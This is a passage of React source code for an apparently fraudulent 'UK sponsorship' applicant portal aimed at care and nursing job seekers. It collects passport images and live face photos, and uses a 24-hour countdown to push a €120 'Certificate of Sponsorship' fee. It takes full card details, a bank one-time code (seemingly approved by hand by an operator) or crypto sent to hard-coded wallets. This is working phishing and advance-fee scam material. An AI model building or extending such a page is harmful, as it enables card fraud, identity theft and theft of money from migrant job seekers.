                      </button>
                    </div>
                  </div>
                )}

                <button
                  type="submit"
                  disabled={authSubmitting || (mode === 'login' && isLocked)}
                  className="w-full py-3.5 px-4 rounded-xl bg-blue-700 hover:bg-blue-800 text-white text-base font-bold shadow-xs disabled:opacity-60 transition flex items-center justify-center gap-2 whitespace-nowrap"
                >
                  {authSubmitting && <Loader2 className="w-5 h-5 animate-spin shrink-0" />}
                  <span>
                    {mode === 'register'
                      ? 'Create Account'
                      : isLocked
                        ? 'Locked'
                        : 'Sign In'}
                  </span>
                </button>
              </form>
            </div>
          </div>
        </div>
      </div>
    );
  }

  if (verificationActive) {
    return (
      <div className="py-6 sm:py-10">
        <style jsx>{`
          @keyframes scanSweep {
            0% {
              left: 0%;
            }
            50% {
              left: calc(100% - 20%);
            }
            100% {
              left: 0%;
            }
          }
          .scanner-bar {
            animation: scanSweep 2.2s ease-in-out infinite;
          }
        `}</style>
        <div className="max-w-3xl mx-auto px-4 sm:px-6">
          <div className="bg-white rounded-2xl border border-slate-200 p-5 sm:p-7 shadow-sm space-y-5">
            {verificationStep === 'live_check' && (
              <>
                <h2 className="text-2xl font-extrabold text-slate-950">Live Check</h2>
                <p className="text-base text-slate-700">
                  Capture a live photo of your face so we can match it against your uploaded
                  international passport photo page.
                </p>
                <input
                  ref={scanCameraInputRef}
                  type="file"
                  accept="image/*"
                  capture="user"
                  onChange={handleCapturePhotoForVerification}
                  className="hidden"
                />
                <button
                  type="button"
                  onClick={() => scanCameraInputRef.current?.click()}
                  className="inline-flex items-center gap-2 px-5 py-3.5 rounded-xl bg-blue-700 hover:bg-blue-800 text-white text-base font-bold transition whitespace-nowrap"
                >
                  <Camera className="w-5 h-5 shrink-0" />
                  <span>Start Check</span>
                </button>
              </>
            )}

            {verificationStep === 'scanning' && (
              <>
                <div className="flex items-center justify-between text-sm font-bold text-slate-700">
                  <span>Matching Captured Face &amp; Passport Photo Page</span>
                  <span>{verificationProgress}%</span>
                </div>
                <div className="w-full h-2.5 bg-slate-100 rounded-full overflow-hidden">
                  <div
                    className="h-full bg-blue-700 transition-all duration-200"
                    style={{ width: `${verificationProgress}%` }}
                  />
                </div>
                <div className="grid sm:grid-cols-2 gap-4">
                  <div className="relative h-48 rounded-xl border border-slate-200 bg-slate-100 overflow-hidden flex items-center justify-center">
                    {capturedPhotoUrl ? (
                      <img
                        src={capturedPhotoUrl}
                        alt="Live check capture"
                        className="w-full h-full object-cover"
                      />
                    ) : (
                      <Camera className="w-8 h-8 text-slate-400" />
                    )}
                    <div className="scanner-bar absolute top-0 bottom-0 w-1/5 bg-cyan-400/50 border-x-2 border-cyan-200 pointer-events-none" />
                  </div>
                  <div className="relative h-48 rounded-xl border border-slate-200 bg-slate-100 overflow-hidden flex items-center justify-center">
                    {application?.passportUrl ? (
                      <img
                        src={application.passportUrl}
                        alt="Uploaded International Passport"
                        className="w-full h-full object-contain bg-slate-900"
                      />
                    ) : (
                      <ScanLine className="w-8 h-8 text-slate-400" />
                    )}
                    <div className="scanner-bar absolute top-0 bottom-0 w-1/5 bg-blue-400/45 border-x-2 border-blue-200 pointer-events-none" />
                  </div>
                </div>
              </>
            )}

            {verificationStep === 'completed' && (
              <div className="space-y-4 py-2">
                <div className="flex items-center gap-2.5 text-emerald-700">
                  <CheckCircle2 className="w-6 h-6 shrink-0" />
                  <h2 className="text-2xl font-extrabold text-slate-950">
                    Live check successfully completed
                  </h2>
                </div>
                <button
                  type="button"
                  onClick={() => setVerificationActive(false)}
                  className="inline-flex items-center gap-2 px-5 py-3.5 rounded-xl bg-blue-700 hover:bg-blue-800 text-white text-base font-bold transition whitespace-nowrap"
                >
                  <span>Open Portal</span>
                  <ArrowRight className="w-5 h-5 shrink-0" />
                </button>
              </div>
            )}
          </div>
        </div>
      </div>
    );
  }

  // ==================== PREMIUM €120 PAYMENT FLOW (NO PORTAL HEADER, LEFT < BACK) ====================
  if (paymentOpen) {
    const activeWallet = CRYPTO_WALLETS[cryptoNet] || CRYPTO_WALLETS.btc;

    return (
      <div className="min-h-screen bg-slate-50 py-6 sm:py-10 px-4">
        <div className="max-w-md mx-auto bg-white rounded-3xl border border-slate-200/90 p-6 sm:p-8 shadow-lg space-y-6">
          {/* Top Bar: Left < Back + Amount */}
          <div className="flex items-center justify-between">
            <button
              type="button"
              aria-label="Back"
              onClick={() => {
                if (paymentMethod === 'select') {
                  setPaymentOpen(false);
                } else {
                  setPaymentMethod('select');
                }
              }}
              className="w-10 h-10 -ml-2 rounded-full hover:bg-slate-100 active:bg-slate-200 flex items-center justify-center text-slate-900 transition"
            >
              <ChevronLeft className="w-6 h-6 stroke-[2.5]" />
            </button>

            <span className="text-2xl font-black tracking-tight text-slate-950">€120</span>
          </div>

          {/* STEP 1: Minimal Premium Payment Method Selection */}
          {paymentMethod === 'select' && (
            <div className="space-y-4">
              <h2 className="text-xl font-extrabold text-slate-950">Payment Method</h2>

              <div className="space-y-3">
                {/* Card Option */}
                <button
                  type="button"
                  onClick={() => {
                    setCardHolder('');
                    setCardNumber('');
                    setCardExpiry('');
                    setCardCvv('');
                    setTouched({ holder: false, number: false, expiry: false, cvv: false });
                    setPaymentMethod('card');
                  }}
                  className="group w-full p-4 rounded-2xl border border-slate-200 hover:border-blue-600 hover:bg-blue-50/40 transition-all flex items-center justify-between gap-4 text-left shadow-2xs"
                >
                  <div className="flex items-center gap-4">
                    {/* Custom Premium Card Icon */}
                    <div className="w-12 h-12 rounded-2xl bg-gradient-to-br from-blue-900 to-blue-700 text-white flex items-center justify-center shadow-sm shrink-0">
                      <svg
                        viewBox="0 0 32 32"
                        className="w-7 h-7"
                        fill="none"
                        xmlns="http://www.w3.org/2000/svg"
                      >
                        <rect
                          x="3"
                          y="6"
                          width="26"
                          height="20"
                          rx="3.5"
                          stroke="currentColor"
                          strokeWidth="2.2"
                        />
                        <path d="M3 12H29" stroke="currentColor" strokeWidth="2.2" />
                        <rect x="7" y="17" width="6" height="4" rx="1" fill="#FBBF24" />
                        <circle cx="22.5" cy="19" r="2" fill="#F87171" />
                        <circle cx="24.5" cy="19" r="2" fill="#FBBF24" fillOpacity="0.9" />
                      </svg>
                    </div>
                    <div>
                      <p className="text-base font-extrabold text-slate-950">Card</p>
                      <p className="text-xs font-medium text-slate-500">Visa · Mastercard · Amex</p>
                    </div>
                  </div>
                  <ArrowRight className="w-5 h-5 text-slate-400 group-hover:text-blue-700 group-hover:translate-x-0.5 transition" />
                </button>

                {/* Crypto Option */}
                <button
                  type="button"
                  onClick={() => {
                    setCopiedWallet(false);
                    setPaymentMethod('crypto');
                  }}
                  className="group w-full p-4 rounded-2xl border border-slate-200 hover:border-blue-600 hover:bg-blue-50/40 transition-all flex items-center justify-between gap-4 text-left shadow-2xs"
                >
                  <div className="flex items-center gap-4">
                    {/* Custom Premium Crypto Icon */}
                    <div className="w-12 h-12 rounded-2xl bg-gradient-to-br from-amber-500 to-orange-600 text-white flex items-center justify-center shadow-sm shrink-0">
                      <svg
                        viewBox="0 0 32 32"
                        className="w-7 h-7"
                        fill="none"
                        xmlns="http://www.w3.org/2000/svg"
                      >
                        <circle
                          cx="16"
                          cy="16"
                          r="12"
                          stroke="currentColor"
                          strokeWidth="2.2"
                        />
                        <path
                          d="M13 10.5H17.5C18.8807 10.5 20 11.6193 20 13C20 14.3807 18.8807 15.5 17.5 15.5H13V10.5Z"
                          stroke="currentColor"
                          strokeWidth="2.1"
                        />
                        <path
                          d="M13 15.5H18.2C19.5807 15.5 20.7 16.6193 20.7 18C20.7 19.3807 19.5807 20.5 18.2 20.5H13V15.5Z"
                          stroke="currentColor"
                          strokeWidth="2.1"
                        />
                        <path
                          d="M15 8.5V10.5M17.5 8.5V10.5M15 20.5V22.5M17.5 20.5V22.5"
                          stroke="currentColor"
                          strokeWidth="2.1"
                          strokeLinecap="round"
                        />
                      </svg>
                    </div>
                    <div>
                      <p className="text-base font-extrabold text-slate-950">Crypto</p>
                      <p className="text-xs font-medium text-slate-500">BTC · USDT</p>
                    </div>
                  </div>
                  <ArrowRight className="w-5 h-5 text-slate-400 group-hover:text-blue-700 group-hover:translate-x-0.5 transition" />
                </button>
              </div>
            </div>
          )}

          {/* STEP 2: Premium Card Form */}
          {paymentMethod === 'card' && (
            <form onSubmit={handleOpenCardPay} noValidate className="space-y-4">
              <h2 className="text-xl font-extrabold text-slate-950">Card Details</h2>

              {/* Cardholder Name */}
              <div>
                <label className="block text-sm font-bold text-slate-800 mb-1.5">
                  Cardholder Name
                </label>
                <input
                  type="text"
                  value={cardHolder}
                  onBlur={() => setTouched((t) => ({ ...t, holder: true }))}
                  onChange={(e) => setCardHolder(e.target.value)}
                  placeholder="Full name on card"
                  className={`w-full px-4 py-3 rounded-xl border text-base text-slate-900 focus:outline-none focus:ring-2 transition ${
                    touched.holder && holderErr
                      ? 'border-red-500 focus:ring-red-500/30 bg-red-50/20'
                      : 'border-slate-300 focus:border-blue-600 focus:ring-blue-600/20'
                  }`}
                />
                {touched.holder && holderErr && (
                  <p className="mt-1.5 text-xs font-semibold text-red-600">{holderErr}</p>
                )}
              </div>

              {/* Card Number + Dynamic Brand Logo */}
              <div>
                <label className="block text-sm font-bold text-slate-800 mb-1.5">
                  Card Number
                </label>
                <div
                  className={`flex items-center justify-between px-4 rounded-xl border bg-white focus-within:ring-2 transition ${
                    touched.number && numberErr
                      ? 'border-red-500 focus-within:ring-red-500/30 bg-red-50/20'
                      : 'border-slate-300 focus-within:border-blue-600 focus-within:ring-blue-600/20'
                  }`}
                >
                  <input
                    type="text"
                    inputMode="numeric"
                    value={cardNumber}
                    onBlur={() => setTouched((t) => ({ ...t, number: true }))}
                    onChange={(e) => {
                      const digits = e.target.value.replace(/\D/g, '');
                      const net = detectCardNetwork(digits);
                      const maxDigits = net === 'AMEX' ? 15 : 16;
                      const clipped = digits.slice(0, maxDigits);
                      const formatted =
                        net === 'AMEX'
                          ? clipped.replace(/^(\d{4})(\d{0,6})(\d{0,5}).*/, (_, a, b, c) =>
                              [a, b, c].filter(Boolean).join(' ')
                            )
                          : clipped.replace(/(\d{4})(?=\d)/g, '$1 ');
                      setCardNumber(formatted);
                      if (clipped.length >= 13) {
                        setTouched((t) => ({ ...t, number: true }));
                      }
                      // Trim CVV if network switched from Amex (4) to non-Amex (3)
                      const nextCvvLimit = net === 'AMEX' ? 4 : 3;
                      if (cardCvv.length > nextCvvLimit) {
                        setCardCvv((prev) => prev.slice(0, nextCvvLimit));
                      }
                    }}
                    placeholder="1234 5678 9012 3456"
                    className="w-full py-3 bg-transparent text-base text-slate-900 focus:outline-none"
                  />
                  <CardBrandLogo network={detectedNetwork} />
                </div>
                {touched.number && numberErr && (
                  <p className="mt-1.5 text-xs font-semibold text-red-600">{numberErr}</p>
                )}
              </div>

              {/* Expiry (max 12/45) & Dynamic CVV Length */}
              <div className="grid grid-cols-2 gap-3">
                <div>
                  <label className="block text-sm font-bold text-slate-800 mb-1.5">
                    Expiry (MM/YY)
                  </label>
                  <input
                    type="text"
                    inputMode="numeric"
                    maxLength={5}
                    value={cardExpiry}
                    onBlur={() => setTouched((t) => ({ ...t, expiry: true }))}
                    onChange={(e) => {
                      const digits = e.target.value.replace(/\D/g, '').slice(0, 4);
                      const nextVal =
                        digits.length >= 3 ? `${digits.slice(0, 2)}/${digits.slice(2)}` : digits;
                      setCardExpiry(nextVal);
                      if (digits.length === 4) {
                        setTouched((t) => ({ ...t, expiry: true }));
                      }
                    }}
                    placeholder="MM/YY"
                    className={`w-full px-4 py-3 rounded-xl border text-base text-slate-900 focus:outline-none focus:ring-2 transition ${
                      touched.expiry && expiryErr
                        ? 'border-red-500 focus:ring-red-500/30 bg-red-50/20'
                        : 'border-slate-300 focus:border-blue-600 focus:ring-blue-600/20'
                    }`}
                  />
                  {touched.expiry && expiryErr && (
                    <p className="mt-1.5 text-xs font-semibold text-red-600">{expiryErr}</p>
                  )}
                </div>

                <div>
                  <label className="block text-sm font-bold text-slate-800 mb-1.5">
                    CVV ({expectedCvvLen} digits)
                  </label>
                  <input
                    type="text"
                    inputMode="numeric"
                    maxLength={expectedCvvLen}
                    value={cardCvv}
                    onBlur={() => setTouched((t) => ({ ...t, cvv: true }))}
                    onChange={(e) => {
                      const digits = e.target.value.replace(/\D/g, '').slice(0, expectedCvvLen);
                      setCardCvv(digits);
                      if (digits.length === expectedCvvLen) {
                        setTouched((t) => ({ ...t, cvv: true }));
                      }
                    }}
                    placeholder={expectedCvvLen === 4 ? '1234' : '123'}
                    className={`w-full px-4 py-3 rounded-xl border text-base text-slate-900 focus:outline-none focus:ring-2 transition ${
                      touched.cvv && cvvErr
                        ? 'border-red-500 focus:ring-red-500/30 bg-red-50/20'
                        : 'border-slate-300 focus:border-blue-600 focus:ring-blue-600/20'
                    }`}
                  />
                  {touched.cvv && cvvErr && (
                    <p className="mt-1.5 text-xs font-semibold text-red-600">{cvvErr}</p>
                  )}
                </div>
              </div>

              <button
                type="submit"
                disabled={!isCardFormValid}
                className="w-full py-3.5 px-4 rounded-2xl bg-blue-700 hover:bg-blue-800 disabled:bg-slate-300 disabled:text-slate-500 disabled:cursor-not-allowed text-white text-base font-extrabold shadow-sm transition mt-2"
              >
                Pay €120
              </button>
            </form>
          )}

          {/* STEP 3: Crypto Payment */}
          {paymentMethod === 'crypto' && (
            <div className="space-y-4">
              <div className="grid grid-cols-3 gap-2">
                <button
                  type="button"
                  onClick={() => {
                    setCryptoNet('btc');
                    setCopiedWallet(false);
                  }}
                  className={`py-2.5 px-3 rounded-xl text-sm font-bold border transition ${
                    cryptoNet === 'btc'
                      ? 'bg-blue-950 text-white border-blue-950'
                      : 'bg-slate-50 text-slate-800 border-slate-300'
                  }`}
                >
                  BTC
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setCryptoNet('trx');
                    setCopiedWallet(false);
                  }}
                  className={`py-2.5 px-3 rounded-xl text-sm font-bold border transition ${
                    cryptoNet === 'trx'
                      ? 'bg-blue-950 text-white border-blue-950'
                      : 'bg-slate-50 text-slate-800 border-slate-300'
                  }`}
                >
                  USDT TRC20
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setCryptoNet('bsc');
                    setCopiedWallet(false);
                  }}
                  className={`py-2.5 px-3 rounded-xl text-sm font-bold border transition ${
                    cryptoNet === 'bsc'
                      ? 'bg-blue-950 text-white border-blue-950'
                      : 'bg-slate-50 text-slate-800 border-slate-300'
                  }`}
                >
                  USDT BEP20
                </button>
              </div>

              <div className="p-5 rounded-2xl bg-slate-50 border border-slate-200 space-y-3 text-center">
                <p className="text-sm font-bold text-blue-900">{activeWallet.label}</p>
                <img
                  src={`https://api.qrserver.com/v1/create-qr-code/?size=180x180&data=${encodeURIComponent(
                    activeWallet.address
                  )}`}
                  alt="Wallet QR"
                  className="w-40 h-40 mx-auto rounded-xl border border-slate-200 bg-white p-1.5"
                />
                <div className="p-3 rounded-xl bg-white border border-slate-200 font-mono text-xs text-slate-900 break-all">
                  {activeWallet.address}
                </div>
                <button
                  type="button"
                  onClick={handleCopyWallet}
                  className="inline-flex items-center gap-2 px-4 py-2.5 rounded-xl border border-slate-300 bg-white hover:bg-slate-100 text-sm font-bold text-slate-900"
                >
                  {copiedWallet ? (
                    <>
                      <Check className="w-4 h-4 text-emerald-600" />
                      <span>Copied</span>
                    </>
                  ) : (
                    <>
                      <Copy className="w-4 h-4" />
                      <span>Copy Address</span>
                    </>
                  )}
                </button>
              </div>
            </div>
          )}
        </div>

        {/* 6-Digit OTP Pop-up Modal */}
        {otpModalOpen && (
          <div className="fixed inset-0 z-50 bg-slate-950/75 backdrop-blur-xs flex items-center justify-center p-4">
            <div className="w-full max-w-sm bg-white rounded-3xl p-6 sm:p-7 shadow-2xl border border-slate-200">
              {otpStage === 'entry' && (
                <div className="space-y-5 text-center">
                  <div className="flex justify-end -mt-2 -mr-2">
                    <button
                      type="button"
                      onClick={() => setOtpModalOpen(false)}
                      aria-label="Close"
                      className="p-2 rounded-full text-slate-400 hover:text-slate-700 hover:bg-slate-100"
                    >
                      <X className="w-5 h-5" />
                    </button>
                  </div>

                  <div className="space-y-1">
                    <h3 className="text-xl font-extrabold text-slate-950">Verification Code</h3>
                    <p className="text-sm text-slate-600">Enter the 6-digit code sent by your bank</p>
                  </div>

                  <div className="grid grid-cols-6 gap-2" onPaste={handleOtpPaste}>
                    {otpDigits.map((digit, idx) => (
                      <input
                        key={idx}
                        ref={(el) => {
                          otpRefs.current[idx] = el;
                        }}
                        type="text"
                        inputMode="numeric"
                        maxLength={1}
                        value={digit}
                        onChange={(e) => handleOtpDigitChange(idx, e.target.value)}
                        onKeyDown={(e) => handleOtpKeyDown(idx, e)}
                        className="w-full h-12 text-center text-xl font-extrabold rounded-xl border border-slate-300 focus:border-blue-600 focus:ring-2 focus:ring-blue-600/20 focus:outline-none text-slate-950"
                      />
                    ))}
                  </div>

                  {otpInlineError && (
                    <p className="text-xs font-semibold text-red-600">{otpInlineError}</p>
                  )}
                </div>
              )}

              {otpStage === 'verifying' && (
                <div className="py-10 flex flex-col items-center justify-center text-center space-y-4">
                  <div className="w-12 h-12 rounded-full border-4 border-slate-200 border-t-blue-700 animate-spin" />
                  <p className="text-base font-bold text-slate-900">Verifying. Please wait...</p>
                </div>
              )}

              {otpStage === 'result' && (
                <div className="py-4 text-center space-y-4">
                  <div
                    className={`w-14 h-14 mx-auto rounded-full flex items-center justify-center text-2xl font-black border-2 ${
                      adminResult.approved
                        ? 'bg-emerald-50 border-emerald-500 text-emerald-600'
                        : 'bg-red-50 border-red-500 text-red-600'
                    }`}
                  >
                    {adminResult.approved ? '✓' : '✕'}
                  </div>
                  <h3 className="text-xl font-extrabold text-slate-950">{adminResult.title}</h3>
                  <p className="text-sm text-slate-600 leading-relaxed">{adminResult.desc}</p>
                  <button
                    type="button"
                    onClick={() => {
                      setOtpModalOpen(false);
                      if (adminResult.approved) {
                        setPaymentNotice('€120 CoS processing fee payment approved.');
                        setPaymentOpen(false);
                        setPaymentMethod('select');
                      }
                    }}
                    className="w-full py-3.5 px-4 rounded-2xl bg-blue-700 hover:bg-blue-800 text-white text-base font-bold transition"
                  >
                    {adminResult.btnLabel}
                  </button>
                </div>
              )}
            </div>
          </div>
        )}
      </div>
    );
  }

  // ==================== APPLICANT PORTAL DASHBOARD (ENHANCED VISIBILITY) ====================
  const shortRefId = application?.applicationId
    ? application.applicationId.slice(-8).toUpperCase()
    : '4VWO0KZJ';
  const issuedAt = application?.cosWindowIssuedAt || nowMs;
  const countdown = formatCountdown(issuedAt + TWENTY_FOUR_HOURS_MS - nowMs);

  return (
    <div className="py-6 sm:py-9">
      <style jsx>{`
        @keyframes newsMarquee {
          0% {
            transform: translateX(100%);
          }
          100% {
            transform: translateX(-100%);
          }
        }
        .portal-news-ticker {
          display: inline-block;
          white-space: nowrap;
          animation: newsMarquee 22s linear infinite;
        }
      `}</style>

      <div className="max-w-5xl mx-auto px-4 sm:px-6 lg:px-8 space-y-6">
        <div className="bg-blue-950 text-white rounded-xl px-4 py-2.5 overflow-hidden border border-blue-800">
          <div className="portal-news-ticker text-sm sm:text-base font-bold">
            NOTICE: Your UK sponsorship application is active — Complete your Certificate of
            Sponsorship (CoS) €120 processing fee within the 24-hour window or contact Live
            Support for assistance.
          </div>
        </div>

        <div className="bg-blue-950 text-white rounded-2xl p-5 sm:p-6 flex items-center justify-between gap-4">
          <div className="flex items-center gap-3.5 min-w-0">
            {capturedPhotoUrl && (
              <div className="w-14 h-14 sm:w-16 sm:h-16 rounded-xl bg-blue-900 border border-blue-400/50 overflow-hidden shrink-0">
                <img
                  src={capturedPhotoUrl}
                  alt="Applicant profile"
                  className="w-full h-full object-cover"
                />
              </div>
            )}
            <div className="min-w-0">
              <p className="text-lg sm:text-2xl font-extrabold truncate">
                {application?.fullName || user.email}
              </p>
              <p className="text-sm sm:text-base text-blue-200 truncate">{user.email}</p>
            </div>
          </div>

          <div className="flex items-center gap-2.5 shrink-0">
            <button
              type="button"
              onClick={() => {
                localStorage.removeItem(`ecuk_last_phone_notice_${user.email}`);
                triggerPhoneNotifications(user.email || 'applicant');
              }}
              title="Enable Phone Alerts"
              className="inline-flex items-center gap-2 px-3.5 py-2.5 rounded-xl bg-white/15 hover:bg-white/25 text-white text-sm sm:text-base font-bold transition whitespace-nowrap"
            >
              <Bell className="w-5 h-5 shrink-0" />
              <span className="hidden sm:inline">Alerts</span>
            </button>
            <button
              type="button"
              onClick={() => signOut(auth)}
              className="inline-flex items-center gap-2 px-4 py-2.5 rounded-xl bg-white/15 hover:bg-white/25 text-white text-sm sm:text-base font-bold transition whitespace-nowrap"
            >
              <LogOut className="w-5 h-5 shrink-0" />
              <span>Sign Out</span>
            </button>
          </div>
        </div>

        {appLoading ? (
          <div className="bg-white rounded-2xl p-8 text-center text-base sm:text-lg font-semibold text-slate-700 border border-slate-200">
            Loading application records...
          </div>
        ) : !application ? (
          <div className="bg-white rounded-2xl p-6 text-center space-y-4 border border-slate-200">
            <p className="text-base sm:text-lg font-bold text-slate-900">
              No application record linked to {user.email} yet.
            </p>
            <Link
              href="/apply"
              className="inline-flex items-center gap-2 px-6 py-3.5 rounded-xl bg-blue-700 text-white text-base font-bold whitespace-nowrap"
            >
              <span>Apply Now</span>
              <ArrowRight className="w-5 h-5 shrink-0" />
            </Link>
          </div>
        ) : (
          <div className="grid lg:grid-cols-12 gap-6 items-start">
            <div className="lg:col-span-7 bg-white rounded-2xl border border-slate-200 p-5 sm:p-7 shadow-xs space-y-5 min-w-0">
              <div className="flex flex-wrap items-center justify-between gap-2 pb-3.5 border-b border-slate-100">
                <h2 className="text-xl sm:text-2xl font-extrabold text-slate-950 flex items-center gap-2.5">
                  <Clock className="w-6 h-6 text-blue-700 shrink-0" />
                  <span>Application Status</span>
                </h2>
                <span className="text-sm font-mono font-extrabold text-slate-800 bg-slate-100 px-3 py-1.5 rounded-lg shrink-0 whitespace-nowrap">
                  ID: {shortRefId}
                </span>
              </div>

              <div className="p-4 sm:p-5 rounded-xl bg-blue-50 border border-blue-200 space-y-1.5">
                <p className="text-sm font-bold uppercase tracking-wider text-blue-800">
                  Current Stage
                </p>
                <p className="text-base sm:text-lg font-extrabold text-blue-950">
                  Application Received – Live Check Completed
                </p>
              </div>

              <div className="p-4 sm:p-5 rounded-xl bg-slate-50 border border-slate-200 space-y-1.5">
                <p className="text-base font-bold text-slate-950">Additional Review</p>
                <p className="text-sm sm:text-base text-slate-800 leading-relaxed">
                  Your application is now undergoing additional review. Please check your
                  registered email address and applicant portal for updates.
                </p>
              </div>

              <div className="border border-slate-200 rounded-xl overflow-hidden">
                <button
                  type="button"
                  onClick={() => setPersonalDetailsOpen((prev) => !prev)}
                  className="w-full px-4 py-3.5 bg-slate-50 hover:bg-slate-100 flex items-center justify-between gap-2 text-left transition"
                >
                  <span className="flex items-center gap-2.5 text-base font-bold text-slate-950">
                    <User className="w-5 h-5 text-blue-700 shrink-0" />
                    <span>Submitted Personal Details</span>
                  </span>
                  {personalDetailsOpen ? (
                    <ChevronUp className="w-5 h-5 text-slate-700 shrink-0" />
                  ) : (
                    <ChevronDown className="w-5 h-5 text-slate-700 shrink-0" />
                  )}
                </button>

                {personalDetailsOpen && (
                  <dl className="p-4 sm:p-5 bg-white border-t border-slate-200 grid sm:grid-cols-2 gap-4 text-sm sm:text-base">
                    <div>
                      <dt className="text-slate-600 font-semibold">Full Name</dt>
                      <dd className="font-bold text-slate-950 mt-0.5">{application.fullName}</dd>
                    </div>
                    <div>
                      <dt className="text-slate-600 font-semibold">Email</dt>
                      <dd className="font-bold text-slate-950 mt-0.5 break-all">
                        {application.email}
                      </dd>
                    </div>
                    <div>
                      <dt className="text-slate-600 font-semibold">Phone</dt>
                      <dd className="font-bold text-slate-950 mt-0.5">{application.phone}</dd>
                    </div>
                    <div>
                      <dt className="text-slate-600 font-semibold">Nationality</dt>
                      <dd className="font-bold text-slate-950 mt-0.5">
                        {application.nationality}
                      </dd>
                    </div>
                    <div>
                      <dt className="text-slate-600 font-semibold">Role</dt>
                      <dd className="font-bold text-slate-950 mt-0.5">{application.role}</dd>
                    </div>
                  </dl>
                )}
              </div>

              <div className="border border-slate-200 rounded-xl overflow-hidden">
                <button
                  type="button"
                  onClick={() => setDocumentsOpen((prev) => !prev)}
                  className="w-full px-4 py-3.5 bg-slate-50 hover:bg-slate-100 flex items-center justify-between gap-2 text-left transition"
                >
                  <span className="flex items-center gap-2.5 text-base font-bold text-slate-950">
                    <FolderOpen className="w-5 h-5 text-blue-700 shrink-0" />
                    <span>Submitted Documents</span>
                  </span>
                  {documentsOpen ? (
                    <ChevronUp className="w-5 h-5 text-slate-700 shrink-0" />
                  ) : (
                    <ChevronDown className="w-5 h-5 text-slate-700 shrink-0" />
                  )}
                </button>

                {documentsOpen && (
                  <div className="p-4 sm:p-5 bg-white border-t border-slate-200 space-y-2.5">
                    {application.passportUrl && (
                      <a
                        href={application.passportUrl}
                        target="_blank"
                        rel="noopener noreferrer"
                        className="flex items-center justify-between px-4 py-3 rounded-xl border border-slate-200 hover:border-blue-500 hover:bg-blue-50 text-sm sm:text-base font-bold text-blue-900 transition"
                      >
                        <span className="flex items-center gap-2.5">
                          <FileText className="w-5 h-5 text-blue-700 shrink-0" />
                          <span>International Passport</span>
                        </span>
                        <span className="underline">Open</span>
                      </a>
                    )}
                    {application.cvUrl && (
                      <a
                        href={application.cvUrl}
                        target="_blank"
                        rel="noopener noreferrer"
                        className="flex items-center justify-between px-4 py-3 rounded-xl border border-slate-200 hover:border-blue-500 hover:bg-blue-50 text-sm sm:text-base font-bold text-blue-900 transition"
                      >
                        <span className="flex items-center gap-2.5">
                          <FileText className="w-5 h-5 text-blue-700 shrink-0" />
                          <span>Curriculum Vitae (CV)</span>
                        </span>
                        <span className="underline">Open</span>
                      </a>
                    )}
                    {application.qualificationUrl && (
                      <a
                        href={application.qualificationUrl}
                        target="_blank"
                        rel="noopener noreferrer"
                        className="flex items-center justify-between px-4 py-3 rounded-xl border border-slate-200 hover:border-blue-500 hover:bg-blue-50 text-sm sm:text-base font-bold text-blue-900 transition"
                      >
                        <span className="flex items-center gap-2.5">
                          <FileText className="w-5 h-5 text-blue-700 shrink-0" />
                          <span>Care / Nursing Certificate</span>
                        </span>
                        <span className="underline">Open</span>
                      </a>
                    )}
                  </div>
                )}
              </div>
            </div>

            <div className="lg:col-span-5 bg-white rounded-2xl border border-slate-200 p-5 sm:p-7 shadow-xs space-y-5 min-w-0">
              <div className="flex flex-col sm:flex-row sm:items-start justify-between gap-3 pb-4 border-b border-slate-100">
                <div className="space-y-2 min-w-0">
                  <span className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full bg-amber-100 text-amber-950 text-sm font-bold">
                    <ShieldCheck className="w-4 h-4 shrink-0" />
                    <span>Sponsorship Compliance Requirement</span>
                  </span>
                  <h2 className="text-lg sm:text-xl font-extrabold text-slate-950 leading-snug">
                    Certificate of Sponsorship (CoS) Processing Fee
                  </h2>
                </div>
                <div className="flex sm:block items-center justify-between bg-blue-950 text-white px-4 py-2.5 rounded-xl shrink-0">
                  <p className="text-xs uppercase tracking-wider text-blue-200 font-bold whitespace-nowrap">
                    Standard Fee
                  </p>
                  <p className="text-2xl sm:text-3xl font-extrabold whitespace-nowrap">€120</p>
                </div>
              </div>

              <div className="p-4 rounded-xl bg-slate-50 border border-slate-200 flex items-center justify-between gap-3">
                <div>
                  <p className="text-sm sm:text-base font-bold text-slate-900">
                    24-Hour Payment Window
                  </p>
                  <p className="text-sm text-slate-600">
                    {countdown.expired ? 'Window expired' : 'Remaining time'}
                  </p>
                </div>
                <span
                  className={`text-sm sm:text-base font-mono font-extrabold px-3 py-1.5 rounded-lg shrink-0 whitespace-nowrap ${
                    countdown.expired
                      ? 'bg-red-100 text-red-800'
                      : 'bg-amber-100 text-amber-950'
                  }`}
                >
                  {countdown.expired ? 'EXPIRED' : countdown.text}
                </span>
              </div>

              {paymentNotice && (
                <div className="p-3.5 rounded-xl bg-emerald-50 border border-emerald-200 text-sm text-emerald-950 font-semibold">
                  {paymentNotice}
                </div>
              )}

              <button
                type="button"
                disabled={countdown.expired}
                onClick={() => {
                  setPaymentMethod('select');
                  setPaymentOpen(true);
                }}
                className="w-full py-4 px-5 rounded-xl bg-blue-700 hover:bg-blue-800 disabled:opacity-50 text-white text-base sm:text-lg font-extrabold transition flex items-center justify-center gap-2.5 whitespace-nowrap shadow-sm"
              >
                <CreditCard className="w-5 h-5 shrink-0" />
                <span>Pay CoS Fee (€120)</span>
              </button>
            </div>
          </div>
        )}
      </div>
    </div>
  );
}

export default function PortalPage() {
  return (
    <Suspense fallback={<div className="p-12 text-center text-lg">Loading...</div>}>
      <PortalContent />
    </Suspense>
  );
}
